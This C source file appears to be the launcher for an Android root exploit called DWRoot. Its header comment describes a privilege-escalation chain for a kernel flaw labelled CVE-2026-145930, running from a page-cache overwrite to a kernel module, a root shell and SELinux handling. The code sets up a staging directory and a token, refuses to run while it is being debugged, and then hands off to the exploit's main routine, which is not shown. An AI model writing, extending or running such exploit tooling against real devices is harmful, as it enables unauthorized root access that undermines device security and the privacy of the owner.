/* DWRoot f171 APK entry point.
 * Executed from the app's nativeLibraryDir as libdw_f171.so with argv[1] =
 * app files directory (stage).  Runs the DirtyWrap (CVE-2026-145930)
 * no-Shizuku full chain: page-cache overwrite -> crash_dump64 bridge ->
 * dfroot.ko -> rs root shell -> ksud insmod (NOENFORCE) + late-load ->
 * SELinux Enforcing verification.
 */
#define _GNU_SOURCE
#include <errno.h>
#include <fcntl.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/stat.h>
#include <sys/utsname.h>
#include <unistd.h>

#define DEFAULT_STAGE_DIR "/data/local/tmp/dwroot"

extern int exp_dw_main(int argc, char **argv);

static const char *pick_stage(int argc, char **argv) {
    if (argc > 1 && argv[1] && argv[1][0] == '/') return argv[1];
    const char *e = getenv("DW_STAGE");
    if (e && e[0] == '/') return e;
    return DEFAULT_STAGE_DIR;
}

static int tracer_pid(void) {
    FILE *f = fopen("/proc/self/status", "r");
    if (!f) return -1;
    char line[256];
    int tp = 0;
    while (fgets(line, sizeof(line), f)) {
        if (strncmp(line, "TracerPid:", 10) == 0) {
            tp = atoi(line + 10);
            break;
        }
    }
    fclose(f);
    return tp;
}

static int ensure_token(const char *stage) {
    char path[300];
    snprintf(path, sizeof(path), "%s/token", stage);
    int fd = open(path, O_RDONLY);
    if (fd >= 0) {
        char buf[64];
        ssize_t n = read(fd, buf, sizeof(buf) - 1);
        close(fd);
        if (n >= 32) return 0;
    }
    unsigned char rnd[16];
    int rf = open("/dev/urandom", O_RDONLY);
    if (rf < 0) return -1;
    ssize_t rn = read(rf, rnd, sizeof(rnd));
    close(rf);
    if (rn != (ssize_t)sizeof(rnd)) return -1;
    static const char hex[] = "0123456789abcdef";
    char tok[40];
    for (int i = 0; i < 16; i++) {
        tok[i * 2] = hex[rnd[i] >> 4];
        tok[i * 2 + 1] = hex[rnd[i] & 15];
    }
    tok[32] = '\n';
    int wf = open(path, O_WRONLY | O_CREAT | O_TRUNC, 0600);
    if (wf < 0) return -1;
    ssize_t wn = write(wf, tok, 33);
    close(wf);
    return wn == 33 ? 0 : -1;
}

int main(int argc, char **argv) {
    setvbuf(stdout, NULL, _IONBF, 0);
    setvbuf(stderr, NULL, _IONBF, 0);
    const char *stage = pick_stage(argc, argv);

    int tp = tracer_pid();
    printf("[*] stage=%s\n", stage);
    printf("[*] TracerPid=%d\n", tp);
    if (tp != 0 && getenv("DW_SELFTEST") == NULL && getenv("DW_BENCH") == NULL) {
        printf("[!] This process is being ptraced (TracerPid=%d).\n"
               "    SELinux denies cross-domain exec from a traced process (EPERM).\n", tp);
        return 9;
    }

    struct utsname u;
    if (uname(&u) == 0) printf("[*] kernel: %s\n", u.release);

    if (mkdir(stage, 0700) != 0 && errno != EEXIST) {
        printf("[!] mkdir %s: %s\n", stage, strerror(errno));
        return 2;
    }
    if (ensure_token(stage) != 0) {
        printf("[!] cannot create %s/token\n", stage);
        return 2;
    }
    char conf[300];
    snprintf(conf, sizeof(conf), "%s/dwroot.conf", stage);
    int cf = open(conf, O_WRONLY | O_CREAT | O_APPEND, 0644);
    if (cf < 0) {
        printf("[!] cannot create %s: %s\n", conf, strerror(errno));
        return 2;
    }
    close(cf);
    char rs[300];
    snprintf(rs, sizeof(rs), "%s/rs", stage);
    if (access(rs, X_OK) != 0) {
        printf("[!] missing executable %s\n", rs);
        return 2;
    }

    char *av[] = { "dwroot", (char *)stage, NULL };
    return exp_dw_main(2, av);
}
